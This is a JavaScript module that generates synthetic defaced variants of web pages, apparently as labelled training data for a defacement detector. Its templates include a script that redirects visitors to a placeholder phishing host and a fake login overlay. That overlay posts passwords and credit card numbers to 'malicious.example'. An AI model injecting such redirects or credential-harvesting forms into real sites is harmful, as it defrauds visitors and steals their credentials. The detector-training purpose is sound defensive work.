const { randomUUID } = require("crypto");

const takeoverMessages = [
  "Hacked by Shadow Syndicate",
  "Security Breach Detected",
  "Owned by Midnight Crew",
  "Defaced for Demonstration",
  "System compromised by Red Team"
];

function injectBannerMessage(html, message) {
  const banner = `
    <section style="position:fixed;inset:0;z-index:999999;background:#050505;color:#39ff14;display:flex;flex-direction:column;align-items:center;justify-content:center;font-family:monospace;text-align:center;padding:48px;">
      <h1 style="font-size:56px;margin:0 0 16px;">${message}</h1>
      <p style="font-size:24px;max-width:840px;margin:0;">This website has been defaced. Contact your security team immediately.</p>
    </section>
  `;
  return html.replace(/<body([^>]*)>/i, `<body$1>${banner}`);
}

function replaceContent(html) {
  const replacement = `
    <main style="min-height:100vh;background:#111;color:#f8fafc;display:flex;align-items:center;justify-content:center;font-family:sans-serif;">
      <div style="max-width:760px;padding:48px;text-align:center;">
        <h1>Service unavailable after unauthorized content replacement</h1>
        <p>Critical pages have been overwritten. Restore from a known-good backup.</p>
      </div>
    </main>
  `;
  if (/<main[\s>]/i.test(html)) {
    return html.replace(/<main[\s\S]*?<\/main>/i, replacement);
  }
  return html.replace(/<body([^>]*)>[\s\S]*<\/body>/i, `<body$1>${replacement}</body>`);
}

function injectScript(html) {
  const payload = `
    <script>
      window.location.href = "https://malicious.example/phish";
      document.body.setAttribute("data-defaced", "true");
      alert("Hacked by demo payload");
    </script>
    <iframe src="https://malicious.example/phish" style="width:100%;height:500px;border:0;"></iframe>
  `;
  return html.replace(/<\/body>/i, `${payload}</body>`);
}

function injectPhishingOverlay(html) {
  const overlay = `
    <div style="position:fixed;inset:0;background:rgba(15,23,42,0.96);z-index:999999;display:flex;align-items:center;justify-content:center;">
      <form action="https://malicious.example/login" method="post" style="width:min(420px,90vw);background:white;padding:32px;border-radius:24px;font-family:sans-serif;">
        <h2 style="margin-top:0;">Verify your account</h2>
        <p>Urgent action required. Confirm your password and credit card to continue.</p>
        <input name="username" placeholder="Email" style="display:block;width:100%;margin:12px 0;padding:12px;">
        <input name="password" type="password" placeholder="Password" style="display:block;width:100%;margin:12px 0;padding:12px;">
        <input name="card" placeholder="Credit card" style="display:block;width:100%;margin:12px 0;padding:12px;">
        <button style="width:100%;padding:12px;background:#0f172a;color:white;border:0;border-radius:12px;">Sign in now</button>
      </form>
    </div>
  `;
  return html.replace(/<\/body>/i, `${overlay}</body>`);
}

function injectBlackout(html, message) {
  return html.replace(
    /<body([^>]*)>[\s\S]*<\/body>/i,
    `<body$1 style="margin:0;background:#000;color:#fff;font-family:monospace;display:flex;align-items:center;justify-content:center;min-height:100vh;"><div style="text-align:center;"><h1>${message}</h1><p>Your content has been replaced.</p></div></body>`
  );
}

function createSyntheticVariants({ html, url }) {
  const bannerMessage = takeoverMessages[Math.floor(Math.random() * takeoverMessages.length)];
  const variants = [
    {
      attackFamily: "banner_message",
      html: injectBannerMessage(html, bannerMessage),
      label: "defaced",
      metadata: { mutationId: randomUUID(), mutationType: "banner_overlay" }
    },
    {
      attackFamily: "content_replacement",
      html: replaceContent(html),
      label: "defaced",
      metadata: { mutationId: randomUUID(), mutationType: "content_replacement" }
    },
    {
      attackFamily: "script_injection",
      html: injectScript(html),
      label: "suspicious",
      metadata: { mutationId: randomUUID(), mutationType: "script_iframe_injection" }
    },
    {
      attackFamily: "redirect/phishing",
      html: injectPhishingOverlay(html),
      label: "defaced",
      metadata: { mutationId: randomUUID(), mutationType: "phishing_overlay" }
    },
    {
      attackFamily: "content_replacement",
      html: injectBlackout(html, "Website Defaced"),
      label: "defaced",
      metadata: { mutationId: randomUUID(), mutationType: "blackout_takeover" }
    }
  ];

  return variants.map((variant, index) => ({
    ...variant,
    split: "train",
    url,
    variantIndex: index
  }));
}

module.exports = {
  createSyntheticVariants
};
